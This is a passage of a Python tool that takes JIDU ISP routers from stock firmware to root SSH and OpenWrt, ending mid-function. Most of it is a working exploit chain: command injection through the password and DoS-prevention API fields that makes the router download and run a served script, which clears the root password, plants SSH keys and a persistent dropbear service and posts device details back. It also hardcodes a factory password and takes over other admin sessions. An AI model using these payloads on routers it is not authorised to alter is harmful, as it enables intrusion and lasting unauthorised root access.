#!/usr/bin/env python3
"""idu — take a JIDU router from locked-down stock firmware to OpenWrt.

Four capabilities. The first three talk to the router's own web API and the
shell it hands us; `breeze` works entirely offline, on a configuration backup:

    detect   identify the model and work out which unlock path applies
    unlock   turn a command injection in the web API into permanent root SSH
    backup   harvest the factory/u-boot credentials and image every partition
    breeze   rebuild a web-UI config backup with root SSH (R2.0.19.0 and older)

The bug
-------
`/WCGI` is a JSON-RPC endpoint. Its `changeUserPassword` handler hashes the new
password by shelling out, roughly:

    printf '%s' "<password>" | openssl dgst -...

`<password>` is interpolated unquoted, so a caller-supplied `$(...)` runs as the
web backend's user — root on the models we tested. The password validator is the
interesting part: it caps length at 32, rejects `|`, but happily passes `$`,
`(`, `)`, `{`, `}` and the whitespace-free `${IFS}`. That rules out a plain
`curl ... | sh`, so this tool ships a script with one payload and runs it with
the next.

Authorised testing only: use this on hardware you own or have written permission
to test. Altering a carrier-supplied unit can break it and may breach your
service terms. Provided as is, without warranty — see the README.
"""

from __future__ import annotations

import argparse
import base64
import contextlib
import dataclasses
import errno
import getpass
import http.server
import ipaddress
import json
import os
import re
import secrets
import shlex
import shutil
import socket
import socketserver
import string
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
from urllib.parse import urlparse

try:
    import requests
    import urllib3
except ImportError:  # pragma: no cover
    sys.exit("missing dependency: pip install requests")

urllib3.disable_warnings()

# --------------------------------------------------------------------------- #
# constants
# --------------------------------------------------------------------------- #
PASSWORD_MAX = 32
PASSWORD_MIN = 8
BANNED_IN_PASSWORD = "|"
GUEST_USER_TYPE = "2"
STAGING_PATH = "/a"

FACTORY_PASSWORD = "Jiocentrum"

# The stock firmware encrypts its configuration backup with this literal string
# as the passphrase. It is a fixed vendor value, not a file this tool reads.
STOCK_BACKUP_KEY = "/etc/server.key"
BREEZE_OUTPUT = "encrypted_backup_mod.tar.gz"
BREEZE_GUIDE = "https://github.com/wpfyorg/idu-unlock/blob/main/docs/BREEZE.md"

# Written into the restored backup so Dropbear comes back after every boot.
IDU_SSH_INIT = """#!/bin/sh /etc/rc.common
START=99
STOP=01
start() { dropbear -R -p 0.0.0.0:22; }
stop()  { killall dropbear; }
reload() { start; }
"""

# The line breeze drops into a file the stock firmware already sources. Guarded:
# mwan3.user fires on every interface event and firewall.user on every reload, so
# an unguarded line would leave a trail of failed daemons behind. The pattern
# matches both our `dropbear -p` and the init script's `dropbear -R -p`.
DROPBEAR_START = ('ps w 2>/dev/null | grep -q "[d]ropbear -" '
                  '|| dropbear -p 0.0.0.0:22')

# Set by --verbose in main(): adds the per-command detail behind each step.
VERBOSE = False

# Whether to print the model/vendor banner. The drivers identify the device once
# (their describe step) and then run several engine commands against it, so they
# pass --no-banner afterwards rather than repeat the same two lines each time.
BANNER = True

MEDIATEK = {"JIDU6101", "JIDU6201", "JIDU6401", "JIDU6601", "JIDU6701"}
QUALCOMM = {"JIDU6111", "JIDU6411", "JIDU6611", "JIDU6711", "JIDU6811", "JIDU6911"}


class IduError(RuntimeError):
    """Anything that should stop the run with a readable message."""


class UnsupportedFirmware(IduError):
    """The firmware cannot run this exploit; stop instead of retrying payloads."""


# --------------------------------------------------------------------------- #
# the web API
# --------------------------------------------------------------------------- #
@dataclasses.dataclass
class Device:
    model: str
    vendor: str
    board: str
    flags: dict

    @property
    def family(self) -> str:
        if self.model in MEDIATEK:
            return "mediatek"
        if self.model in QUALCOMM:
            return "qualcomm"
        return "unknown"


class Api:
    """JSON-RPC client for /WCGI, with the (fiddly) login dance baked in.

    The sequence the backend insists on: preLogin, login, then postLogin with
    ``Authorization: Bearer <bearer>`` — and every later call needs that header
    *and* the ``sysauth`` cookie the login reply hands back. The reply's token is
    ``<bearer>-<session>``, split between the two.

    Only one admin session may exist at a time. A session someone else left
    sitting is taken over rather than waited out, because on some units its slot
    never expires; logout() is then courtesy rather than a requirement.
    """

    def __init__(self, base: str, timeout: float = 20.0):
        host = urlparse(base).hostname or base
        self.base = base.rstrip("/")
        self.host = host
        self.url = self.base + "/WCGI"
        self.timeout = timeout
        self.http = requests.Session()
        self.http.verify = False
        self.token: str | None = None
        self.device: Device | None = None

    # -- plumbing ---------------------------------------------------------- #
    def call(self, method: str, params: dict | None = None) -> dict:
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        payload = {"id": secrets.token_hex(4), "method": method, "params": params or {}}
        try:
            response = self.http.post(self.url, json=payload, headers=headers,
                                      timeout=self.timeout)
        except requests.exceptions.RequestException as problem:
            raise IduError(
                f"cannot reach the router at {self.base} ({type(problem).__name__}).\n"
                "    Is it powered on, and is this computer on its network?\n"
                "    If it lives at a different address, pass --router URL.") from problem
        self._absorb_auth_cookie(response)
        try:
            return response.json()
        except ValueError:
            raise IduError(f"{method}: non-JSON reply ({response.text[:120]!r})")

    def _absorb_auth_cookie(self, response) -> None:
        """Keep the session cookie the router sets with an unusable Path.

        The login reply carries ``Set-Cookie: sysauth=…; Secure; SameSite=Strict;
        HttpOnly; path=https://<host>``. That "path" is not a legal cookie path,
        so requests drops the cookie and never sends it back — every call after
        login is then answered with ERR_UNAUTHORIZED_OR_EXPIRED, which reads like
        a hardened API rather than a cookie the client threw away. Re-store it
        against "/" and reuse it for the rest of the session.
        """
        raw = response.headers.get("Set-Cookie") or ""
        try:                                # the joined header can be lossy
            raw = ", ".join(response.raw.headers.getlist("Set-Cookie")) or raw
        except Exception:                   # noqa: BLE001
            pass
        match = re.search(r"sysauth=([^;,\s]+)", raw)
        if match:
            self.http.cookies.set("sysauth", match.group(1),
                                  domain=self.host, path="/")

    @staticmethod
    def _ok(reply: dict) -> bool:
        return reply.get("status") == "OK" or str(reply.get("code", "")).startswith("OK_")

    # -- session ----------------------------------------------------------- #
    def connect(self, user: str, password: str, patience: int = 900) -> Device:
        self.call("preLogin")

        deadline = time.time() + patience
        post = None
        while True:
            reply = self.call("login", {"username": user, "password": password})
            code = reply.get("code")
            if self._ok(reply):
                break
            if code == "ERR_LOGIN_DUPLICATE_ADMIN":
                # A sitting session can be taken over the way the vendor's own
                # web UI does it: answer the refusal with postLogin naming that
                # session's loggedId. Waiting is not an option on some units —
                # the slot never expires, so the retry loop below only burns the
                # whole patience budget and then advises logging out of a web UI
                # that cannot clear it either.
                held = reply.get("results") or {}
                if held.get("token") and held.get("loggedId"):
                    print("[*] another admin session is open - taking it over "
                          "(that logs the other one out)", flush=True)
                    self.token = held["token"].split("-", 1)[0]
                    post = self.call("postLogin", {
                        "loggedId": held["loggedId"],
                        "authHeader": f"Bearer {self.token}"})
                    break
                if time.time() >= deadline:
                    raise IduError(
                        "another admin session is still open. Log out of the web UI "
                        "(or reboot the router) and try again.")
                time.sleep(10)
                continue
            if code == "ERR_LOGIN_CREDENTIALS_FAIL":
                raise IduError("the router rejected those credentials "
                                f"({user}/{password}). Wrong password, or the router "
                                "is not in the expected state.")
            raise IduError(f"login failed: {code} {reply.get('message', '')}")

        results = reply.get("results") or {}
        self.token = self.token or results.get("token")   # takeover sets it early
        if self.token and "-" in self.token:
            # the reply hands back "<bearer>-<session>": the Authorization header
            # takes the first half, the sysauth cookie the second
            self.token, session = self.token.split("-", 1)
            self.http.cookies.set("sysauth", session, domain=self.host, path="/")
        if not self.token:
            raise IduError("login succeeded but returned no session token")

        flags = results.get("deviceFlags") or {}
        self.device = Device(model=flags.get("DEVICE_MODEL", "unknown"),
                             vendor=flags.get("DEVICE_SYSTEM_NAME", "?"),
                             board=flags.get("BOARD_NAME", "?"),
                             flags=flags)

        if post is None:
            post = self.call("postLogin")
        if post.get("code") == "ERR_POSTLOGIN_FACTORY_RESET":
            raise IduError(
                "the router is factory-reset, and its API stays locked until the "
                "setup wizard has been completed.\n"
                "    Open the router web UI in a browser, finish the setup (which "
                "sets the admin password), then run this again with that password.")
        if not self._ok(post):
            raise IduError(f"postLogin failed: {post.get('code')} "
                            f"{post.get('message', '')}")
        return self.device

    def logout(self) -> None:
        if not self.token:
            return
        with contextlib.suppress(Exception):
            self.call("logout")
        self.token = None

    @contextlib.contextmanager
    def session(self, user: str, password: str, patience: int = 900):
        try:
            yield self.connect(user, password, patience)
        finally:
            self.logout()

    # -- user management --------------------------------------------------- #
    def users(self) -> list:
        reply = self.call("getUsers")
        if not self._ok(reply):
            raise IduError(f"getUsers failed: {reply.get('code')}")
        found = reply.get("results") or {}
        if isinstance(found, dict):
            found = found.get("results") or []
        return found if isinstance(found, list) else []

    def guest_record(self) -> dict:
        for record in self.users():
            if str(record.get("userType", "")) == GUEST_USER_TYPE:
                return record
        raise IduError("no guest account (userType=2) present; nothing safe to target")

    def set_password(self, record_id: str, password: str) -> dict:
        # userType 2 keeps the handler off its admin-session-kill branch.
        return self.call("changeUserPassword", {
            "recordId": record_id,
            "password": password,
            "changePassword": "1",
            "userType": GUEST_USER_TYPE,
        })


# --------------------------------------------------------------------------- #
# turning shell into passwords
# --------------------------------------------------------------------------- #
def random_salt() -> str:
    """A 3-char prefix that satisfies the password policy.

    The router refuses the last three passwords used on an account, and a
    download payload always evaluates to its literal prefix, so the prefix has to
    change between runs. Three characters keeps the 32-char budget intact.
    """
    return (secrets.choice(string.ascii_uppercase)
            + secrets.choice(string.ascii_lowercase)
            + secrets.choice(string.digits))


class Injector:
    """Encodes a shell command as a password the firmware will evaluate."""

    def __init__(self, salt: str | None = None):
        self.salt = salt or random_salt()
        self.staging_path = STAGING_PATH

    def encode(self, command: str) -> str:
        expr = command.replace(" ", "${IFS}")
        password = f"{self.salt}$({expr})"
        if len(password) > PASSWORD_MAX and len(self.salt) > 2:
            salt = self.salt[:2]
            password = f"{salt}$({expr})"
        if len(password) > PASSWORD_MAX:
            over = len(password) - PASSWORD_MAX
            raise IduError(
                f"payload is {len(password)} chars, {over} over the {PASSWORD_MAX}-char "
                f"budget: {password!r}\n"
                "    Shorten the address (a 13-char IPv4 fits), or give the host a "
                "shorter name.")
        if any(bad in password for bad in BANNED_IN_PASSWORD):
            raise IduError(f"payload contains a character the firmware rejects: {password!r}")
        if len(password) < PASSWORD_MIN:
            raise IduError(f"payload is shorter than the {PASSWORD_MIN}-char minimum")
        return password

    def download(self, address: str, path: str = STAGING_PATH) -> str:
        cmd = f"curl {address}>{path}"
        expr = cmd.replace(" ", "${IFS}")
        if len(f"{self.salt}$({expr})") > PASSWORD_MAX and path == STAGING_PATH:
            cmd = f"curl {address}>a"
            path = "a"
        self.staging_path = path
        expr = cmd.replace(" ", "${IFS}")
        if len(f"{self.salt}$({expr})") > PASSWORD_MAX:
            return Injector(self.salt[:2]).encode(cmd)
        return self.encode(cmd)

    def execute(self, path: str | None = None) -> str:
        path = path or self.staging_path
        return self.encode(f"sh {path}")

    def literal(self, length: int = 16) -> str:
        """A random password with no shell metacharacters, for the history probe.

        `!` is not a metacharacter for a non-interactive sh, but the JIDU6101
        R3.2 policy refuses an all-alphanumeric password with
        ERR_WEB_USER_INVALID_PASSWORD, so one special character is mandatory.
        """
        alphabet = string.ascii_letters + string.digits
        prefix = self.salt + "!"
        body = "".join(secrets.choice(alphabet)
                       for _ in range(max(0, length - len(prefix))))
        return (prefix + body)[:PASSWORD_MAX]


# --------------------------------------------------------------------------- #
# serving the installer
# --------------------------------------------------------------------------- #
class _Beacon(http.server.BaseHTTPRequestHandler):
    document = b""
    hits: list = []
    logfile: str | None = None

    def _note(self, text: str) -> None:
        _Beacon.hits.append(text)
        if _Beacon.logfile:
            with open(_Beacon.logfile, "a", encoding="utf-8") as handle:
                handle.write(text + "\n")

    def do_GET(self):  # noqa: N802
        self._note(f"GET {self.client_address[0]} {self.path}")
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(_Beacon.document)))
        self.end_headers()
        self.wfile.write(_Beacon.document)

    def do_POST(self):  # noqa: N802
        size = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(size).decode("utf-8", "replace") if size else ""
        self._note(f"POST {self.client_address[0]} {self.path}\n{body}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *args):  # keep stderr clean
        pass


def _running_in_wsl() -> bool:
    """True inside a WSL1/WSL2 distro. WSL2 NAT cannot receive LAN callbacks."""
    if not sys.platform.startswith("linux"):
        return False
    if os.environ.get("WSL_DISTRO_NAME"):
        return True
    try:
        with open("/proc/version", encoding="utf-8", errors="replace") as handle:
            return "microsoft" in handle.read().lower()
    except OSError:
        return False


def _port_error(port: int, problem: OSError) -> IduError:
    """Turn a bind failure into the actual fix, not a generic 'port is busy'.

    Two failures look alike but have different answers: EACCES on Linux means
    the port is privileged (port 80 needs root), while EADDRINUSE means another
    process holds it. The old message sent every Linux user to ``lsof``.
    """
    in_use = problem.errno in (errno.EADDRINUSE, 10048)      # 10048 = WSAEADDRINUSE
    denied = problem.errno in (errno.EACCES, 10013)         # 10013 = WSAEACCES

    if os.name == "nt":
        holder = f"netstat -ano | findstr :{port}"
        if denied:
            return IduError(
                f"cannot listen on port {port}: permission denied.\n"
                "    Windows is refusing the bind. Run PowerShell as Administrator,\n"
                "    and check that another program is not holding the port.\n"
                f"    Find the holder with:  {holder}")
        if in_use:
            return IduError(
                f"cannot listen on port {port}: already in use.\n"
                "    The router has to fetch the installer from us, so that port must\n"
                f"    be free.\n    Find the holder with:  {holder}")
        return IduError(f"cannot listen on port {port}: {problem}\n"
                        f"    Find the holder with:  {holder}")

    if denied:
        hint = (
            "    Port 80 is privileged, so binding it needs root.\n"
            "    Re-run the command with sudo, for example:\n"
            "      sudo ./flash.sh unlock")
        if sys.platform == "darwin":
            hint += (
                "\n    macOS has no unprivileged low-port setting; sudo is the\n"
                "    supported way to bind port 80. (The Linux sysctl does not\n"
                "    exist on macOS.)")
        else:
            hint += (
                "\n    Or allow unprivileged low ports until the next reboot:\n"
                "      sudo sysctl net.ipv4.ip_unprivileged_port_start=80")
        if _running_in_wsl():
            hint += (
                "\n    WSL2's default NAT also stops the router reaching the VM. If the\n"
                "    callback address starts with 172., run .\\flash.ps1 natively on\n"
                "    Windows (or use Git Bash), or enable mirrored networking in\n"
                "    %UserProfile%\\.wslconfig.")
        return IduError(f"cannot listen on port {port}: permission denied.\n{hint}")

    if in_use:
        return IduError(
            f"cannot listen on port {port}: already in use.\n"
            "    The router has to fetch the installer from us, so that port must be\n"
            "    free.\n"
            f"    Find the holder with:  lsof -nP -iTCP:{port} -sTCP:LISTEN")

    return IduError(f"cannot listen on port {port}: {problem}")


class Callback:
    """Tiny HTTP server the router fetches the installer from."""

    def __init__(self, document: str, port: int = 80, logfile: str | None = None):
        _Beacon.document = document.encode()
        _Beacon.hits = []
        _Beacon.logfile = logfile
        # On Windows SO_REUSEADDR also lets a second socket claim a port another
        # process is already serving, which would split the router's requests
        # between us and that process. Bind exclusively there instead.
        socketserver.TCPServer.allow_reuse_address = os.name != "nt"
        try:
            self.server = socketserver.TCPServer(("0.0.0.0", port), _Beacon)
        except OSError as problem:
            raise _port_error(port, problem) from problem
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    def __enter__(self):
        self.thread.start()
        return self

    def __exit__(self, *exc):
        self.server.shutdown()

    @property
    def hits(self) -> list:
        return _Beacon.hits


def address_reaching(host: str) -> str:
    """The local IPv4 address the router will see us on."""
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect((host, 80))
        return probe.getsockname()[0]
    finally:
        probe.close()


def callback_address(host: str, override: str | None = None) -> str:
    """The address to put in the payload, with the impossible cases caught early.

    ``address_reaching`` returns the source address for the route to the router,
    which is normally the LAN address. A VPN or WSL2's NAT can make that a
    private address the router cannot dial; the unlock then waits a minute for a
    callback that can never arrive. Fail with the fix instead.
    """
    address = override or address_reaching(host)
    try:
        local = ipaddress.ip_address(address)
    except ValueError as problem:
        raise IduError(f"--address {address!r} is not an IP address") from problem
    if not isinstance(local, ipaddress.IPv4Address):
        raise IduError(f"the callback address must be IPv4, not {address}")
    if local.is_loopback or local.is_unspecified or local.is_multicast:
        raise IduError(
            f"the callback address is {address}, which the router cannot reach.\n"
            "    Pass --address with this computer's LAN address.")

    # WSL2's default NAT puts the distro on 172.16.0.0/12 while the router is on
    # the Windows LAN. The router can reach Windows, not the VM behind it.
    if (_running_in_wsl()
            and local in ipaddress.ip_network("172.16.0.0/12")):
        try:
            router = ipaddress.ip_address(socket.gethostbyname(host))
        except (OSError, ValueError):
            router = None
        if router is None or router not in ipaddress.ip_network("172.16.0.0/12"):
            raise IduError(
                f"the callback address is {address}, a WSL2 NAT address that the "
                f"router at {host} cannot reach.\n"
                "    Run .\\flash.ps1 natively on Windows (recommended), or use Git Bash.\n"
                "    If you need WSL, enable mirrored networking in "
                "%UserProfile%\\.wslconfig\n"
                "    and allow Python through Windows Firewall; or set up a port proxy\n"
                "    and pass --address with the Windows LAN address.")
    return address


# --------------------------------------------------------------------------- #
# ssh / scp transport
# --------------------------------------------------------------------------- #
def require_tool(name: str) -> None:
    """Fail readably when ssh/scp/ssh-keygen is missing.

    Windows ships the OpenSSH client as an optional feature, so a bare
    ``FileNotFoundError`` from subprocess is the usual first experience there.
    """
    if shutil.which(name) is not None:
        return
    raise IduError(
        f"`{name}` is not installed, or not on PATH.\n"
        "    Windows: install the OpenSSH client once, in an administrator "
        "PowerShell:\n"
        "      Add-WindowsCapability -Online -Name OpenSSH.Client~~~~0.0.1.0\n"
        "    Linux: install the openssh-client package (macOS has it built in).")


def _expect(argv: list, password: str, timeout: int) -> subprocess.CompletedProcess:
    """Run argv under expect, answering a password prompt once."""
    tcl = """
set timeout __T__
spawn {*}$argv
expect {
    -re "(?i)password:"      { send "$env(IDU_PW)\\r"; exp_continue }
    -re "(?i)\\(yes/no\\)"   { send "yes\\r"; exp_continue }
    eof
}
catch wait r
exit [lindex $r 3]
""".replace("__T__", str(timeout))
    env = dict(os.environ, IDU_PW=password or "")
    return subprocess.run(["expect", "-c", tcl] + argv, capture_output=True,
                          text=True, timeout=timeout + 60, env=env)


class Shell:
    """ssh/scp to the router, authenticating by key or by password."""

    def __init__(self, host: str, key: str | None = None, password: str | None = None,
                 user: str = "root"):
        if key is None and password is None:
            raise ValueError("Shell needs a key or a password")
        require_tool("ssh")
        self.host, self.key, self.password = host, key, password
        self.user = user

    # -- option building --------------------------------------------------- #
    def _opts(self) -> list:
        opts = ["-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                "-o", "ConnectTimeout=10"]
        if self.password is None:
            opts += ["-i", self.key, "-o", "IdentitiesOnly=yes", "-o", "BatchMode=yes"]
        elif self.password == "":
            # Root has no password after `passwd -d root`, and dropbear accepts
            # the "none" method for that account. No prompt, so no expect.
            opts += ["-o", "PubkeyAuthentication=no",
                     "-o", "PreferredAuthentications=none",
                     "-o", "BatchMode=yes"]
        else:
            opts += ["-o", "PubkeyAuthentication=no", "-o", "NumberOfPasswordPrompts=1",
                     "-o", "PreferredAuthentications=password"]
        return opts

    def _exec(self, argv: list, timeout: int) -> subprocess.CompletedProcess:
        if self.password is None or self.password == "":
            return subprocess.run(argv, capture_output=True, text=True, timeout=timeout)
        return _expect(argv, self.password, timeout)

    # -- operations -------------------------------------------------------- #
    def run(self, command: str, timeout: int = 300, check: bool = True) -> str:
        argv = ["ssh"] + self._opts() + [f"{self.user}@{self.host}", command]
        result = self._exec(argv, timeout)
        if check and result.returncode != 0:
            raise IduError(f"remote command failed: {command}\n"
                            f"    {result.stderr.strip()[:200]}")
        return result.stdout

    def send(self, local: str, remote: str, timeout: int = 900) -> None:
        # -O forces the legacy scp protocol, which dropbear speaks.
        require_tool("scp")
        argv = ["scp", "-O"] + self._opts() + [local, f"{self.user}@{self.host}:{remote}"]
        result = self._exec(argv, timeout)
        if result.returncode != 0:
            raise IduError(f"scp failed: {result.stderr.strip()[:200]}")

    def fetch(self, remote: str, local: str, timeout: int = 900) -> None:
        with open(local, "wb") as handle:
            argv = ["ssh"] + self._opts() + [f"{self.user}@{self.host}", f"cat {remote}"]
            proc = subprocess.Popen(argv, stdout=handle, stderr=subprocess.PIPE)
            _, err = proc.communicate(timeout=timeout)
            if proc.returncode != 0:
                raise IduError(f"read {remote} failed: {err.decode().strip()[:200]}")

    def alive(self, timeout: int = 12) -> bool:
        try:
            result = self._exec(["ssh"] + self._opts()
                                + [f"{self.user}@{self.host}", "true"], timeout)
            return result.returncode == 0
        except Exception:  # noqa: BLE001
            return False

    def wait(self, seconds: int, what: str, interval: int = 5) -> None:
        print(f"[*] waiting up to {seconds}s for {what} ...", flush=True)
        for _ in range(max(1, seconds // interval)):
            if self.alive():
                print(f"[+] {what} is reachable")
                return
            time.sleep(interval)
        raise IduError(f"timed out waiting for {what}")


# --------------------------------------------------------------------------- #
# unlock: injection -> root ssh
# --------------------------------------------------------------------------- #
def installer_script(address: str, pubkey: str | None = None) -> str:
    """The script the router downloads: root access, and keeps dropbear alive.

    The root password is cleared whether or not a key is supplied.

    The vendor's /etc/init.d/dropbear force-disables SSH on every boot of a
    Release build, and this firmware has no /etc/init.d/rc.local, so persistence
    needs an init script of our own ordered after theirs.
    """
    key_block = "" if not pubkey else f"""\
KEY={shlex.quote(pubkey.strip())}
mkdir -p /root/.ssh /etc/dropbear
for f in /root/.ssh/authorized_keys /etc/dropbear/authorized_keys; do
    touch "$f"
    grep -qF "$KEY" "$f" 2>/dev/null || echo "$KEY" >> "$f"
    chmod 600 "$f"
done
chmod 700 /root/.ssh

"""
    return f"""#!/bin/sh
CB={shlex.quote(address)}
passwd -d root
{key_block}cat > /etc/init.d/idu-ssh <<'INIT'
#!/bin/sh /etc/rc.common
START=99
STOP=01
start() {{ dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1; return 0; }}
stop()  {{ killall dropbear >/dev/null 2>&1; return 0; }}
reload() {{ start; }}
INIT
chmod +x /etc/init.d/idu-ssh
ln -sf ../init.d/idu-ssh /etc/rc.d/S99idu-ssh
ln -sf ../init.d/idu-ssh /etc/rc.d/K01idu-ssh

dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1
{{
    echo "id: $(id)"
    echo "key: $(wc -l < /root/.ssh/authorized_keys 2>/dev/null || echo 0) line(s)"
    echo "persist: $(ls /etc/rc.d/ | tr '\\n' ' ')"
    echo "sshd: $(netstat -lnt 2>/dev/null | grep -c ':22')"
}} | curl -s -X POST --data-binary @- http://$CB/beacon 2>&1
echo installed
"""


class Vector:
    """A way to make the router execute a shell command as root.

    Each vector owns its own constraints and delivery mechanics; `unlock` just
    walks the list until one lands.
    """

    name = "vector"

    def execute(self, api: Api, address: str) -> None:
        raise NotImplementedError


class PasswordVector(Vector):
    """Injection through changeUserPassword.

    The vulnerable shell-out is the password-history hash, not the passwd call:
    the handler interpolates the new password into a double-quoted command, so
    `$(...)` runs as root. The field validates 8..32 chars and permits `$`,
    `(`, `)`, `{`, `}` and `${IFS}`, but rejects `|`, so the installer arrives
    in two steps: fetch it into a staging file, then run that file.

    Older builds (R2.0.18.2 and earlier) have no password-history function and
    wrap the password in single quotes, so the payload is inert. `execute`
    probes for password history first and stops with an explanation instead of
    waiting a minute for a callback that can never arrive.
    """

    name = "changeUserPassword (password-history hash)"

    def __init__(self, force: bool = False):
        self.force = force

    def execute(self, api: Api, address: str) -> None:
        guest = api.guest_record()
        print(f"    targeting guest record {guest.get('recordId')}")

        # A literal password change is a safe probe. On a build with
        # savePasswdHistory() it replaces the history string (appending a hash,
        # or dropping the oldest when full); on the builds examined, an older
        # build never touches it, which is the signal this tool uses to stop
        # before sending a payload.
        before = guest.get("passwdHistory") or ""
        print("    probing for password-history support ...")
        reply = api.set_password(guest["recordId"], Injector().literal())
        if not Api._ok(reply):
            raise IduError(f"history probe rejected: {reply.get('code')} "
                            f"{reply.get('message', '')}")
        guest = api.guest_record()
        after = guest.get("passwdHistory") or ""
        if after and after != before:
            print("    password-history shell-out present")
        elif self.force:
            print("    warning: no password history recorded; forcing the "
                  "payloads anyway")
        elif "passwdHistory" not in guest:
            # Some builds omit passwdHistory entirely. Without another execution
            # signal, this field cannot establish whether injection is active.
            # A slow successful request does not prove that the shell evaluated
            # the password. Do not send exploit payloads without independent evidence.
            raise UnsupportedFirmware(
                "this build omits passwdHistory, so shell execution cannot be "
                "confirmed safely.\n"
                "    Pass --force only if you have independently verified this "
                "firmware is injectable.\n"
                "    If the web UI still offers Backup and Restore, use the\n"
                "    offline breeze method instead:\n"
                f"      {BREEZE_GUIDE}\n"
                "      ./flash.sh breeze <config-backup>\n"
                "    Otherwise the fallback is the u-boot/UART console.")
        else:
            raise UnsupportedFirmware(
                "this build does not record password history, so the "
                "changeUserPassword API cannot be injected.\n"
                "    The handler accepted a literal password but added no new "
                "history entry.\n"
                "    On the builds examined, that also means this handler's "
                "vulnerable\n"
                "    shell-out is absent. Builds before R2.0.19 behave this "
                "way. The guest\n"
                "    password changed; no password payload was sent. Pass "
                "--force to send\n"
                "    the payloads anyway.\n"
                "    If the web UI still offers Backup and Restore, use the\n"
                "    offline breeze method instead:\n"
                f"      {BREEZE_GUIDE}\n"
                "      ./flash.sh breeze <config-backup>\n"
                "    Otherwise the fallback is the u-boot/UART console.")

        injector = Injector()
        for label, payload in (("fetch", injector.download(address)),
                               ("run", injector.execute())):
            reply = api.set_password(guest["recordId"], payload)
            if not Api._ok(reply):
                raise IduError(f"{label} payload rejected: {reply.get('code')} "
                                f"{reply.get('message', '')}")
            print(f"    {label} payload accepted ({len(payload)} chars)")
            time.sleep(3)


def dos_payload(command: str) -> str:
    """Wrap a command for the DoS-prevention field.

    `icmpControl` is concatenated into
    ``iptables ... --limit <v>/sec --limit-burst <v> ...`` and lands in that
    line *twice*. Leading with a valid iptables term gives the first insertion
    something it can parse, and the trailing ``#`` comments out the rest of the
    line — including the second insertion — so the command runs once.
    """
    if "\n" in command:
        raise IduError("a single-line command is required here")
    return f"1 -j RETURN; {command} ; #"


class DosPreventionVector(Vector):
    """Injection through setDosPreventions — the route after changeUserPassword.

    The request wrapper copies `icmpControl` out of the request with no
    validation, and the model concatenates it into an iptables command. Unlike
    the password field there is no length cap and no character filter, so this
    route can carry the whole installer in one line. The settings that were
    enabled before the injection are put back afterwards, because the payload
    itself is a live iptables rule.
    """

    name = "setDosPreventions (icmpControl, R3.x)"

    def execute(self, api: Api, address: str) -> None:
        reply = api.call("getDosPreventions")
        if not Api._ok(reply):
            raise IduError(f"cannot read DoS settings: {reply.get('code')} "
                           f"{reply.get('message', '')}")
        before = reply.get("results") or {}

        # The router fetches the installer itself. Keep the command on one line:
        # dos_payload refuses anything that would split the iptables command it
        # is spliced into.
        payload = dos_payload(f"curl -s {address}>{STAGING_PATH}; sh {STAGING_PATH}")

        # Only the fields that were enabled need restoring; the setter treats an
        # omitted field as the "0"/default it starts from, so a partial call puts
        # the disabled ones back too.
        restore: dict = {}
        for status, value, default in (
                ("synPacketStatus", "synPackets", "128"),
                ("udpConnectionStatus", "udpConnection", "64"),
                ("icmpPingStatus", "icmpPing", "20"),
                ("icmpControlStatus", "icmpControl", "20")):
            if before.get(status) == "1":
                restore[status] = "1"
                restore[value] = before.get(value, default)

        try:
            response = api.call("setDosPreventions",
                                {"icmpControlStatus": "1", "icmpControl": payload})
            if not Api._ok(response):
                raise IduError(f"payload rejected: {response.get('code')} "
                               f"{response.get('message', '')}")
            print(f"    {len(payload)}-char icmpControl payload sent")
        finally:
            # The command has already run by the time the call returns. Report
            # a failed restore as its own warning: it must not change the
            # outcome, but the user has to know the settings may remain set.
            try:
                restored = api.call("setDosPreventions", restore)
            except Exception as problem:
                print("    warning: could not restore DoS settings "
                      f"({type(problem).__name__}); check them in the router "
                      "web UI", file=sys.stderr)
            else:
                if not Api._ok(restored):
                    print("    warning: could not restore DoS settings "
                          f"({restored.get('code', 'unknown')}); check them in "
                          "the router web UI", file=sys.stderr)


@dataclasses.dataclass
class Verdict:
    """Assessment of whether a unit can be unlocked, from read-only probes."""

    model: str
    firmware: str
    vectors: list
    evidence: list
    test_required: bool = False
    method_closed: bool = False
    dos_available: bool = False
    dos_unknown: bool = False

    @property
    def unlockable(self) -> bool:
        return bool(self.vectors) and (
            self.dos_available or self.dos_unknown
            or (not self.test_required and not self.method_closed))


def firmware_version(api: Api) -> str:
    reply = api.call("getFirmwareDetails")
    results = reply.get("results") or {}
    return str(results.get("firmwareVersion") or "")


def _release(version: str) -> tuple | None:
    match = re.search(r"_R(\d+(?:\.\d+)+)", version or "")
    return tuple(int(part) for part in match.group(1).split(".")) if match else None


# Newest build confirmed to still run the changeUserPassword shell-out, by
# family. On MTK (6j01) the fix had landed by R3.2.3 — read out of a stock
# JIDU6701 rootfs — and a member-confirmed working build is R3.2.0. Qualcomm
# (6j11) builds lag behind: a unit on R3.2.6 still took the injection (member
# report). Anything newer than a family's cutoff reports TEST. The default
# covers a device whose family is unknown, and stays where it always was.
PASSWORD_CUTOFF = {"mediatek": (3, 2, 0), "qualcomm": (3, 2, 6)}
DEFAULT_CUTOFF = (3, 2, 0)

# The exploit is the password-history hash, not the passwd call. A stock
# JIDU6801 R2.0.18.2 rootfs has no savePasswdHistory() at all: its setPassword()
# wraps the password in single quotes, so `$(...)` stays literal and the API
# just accepts an ordinary password. R2.0.19.6 is the oldest rootfs confirmed
# to carry the vulnerable double-quoted hash. Everything below R2.0.19 is
# therefore treated as closed for changeUserPassword; the 19.x builds before
# 19.6 are an unknown window.
PASSWORD_FLOOR = {"mediatek": (2, 0, 19)}
PASSWORD_CONFIRMED = {"mediatek": (2, 0, 19, 6)}

# The vendor fixed the handler by R3.2.3 on MTK: it now uses
# luci.sys.user.setpasswd instead of a shell-out.
PASSWORD_FIXED = {"mediatek": (3, 2, 3)}


def _at_least(release: tuple, floor: tuple) -> bool:
    width = max(len(release), len(floor))
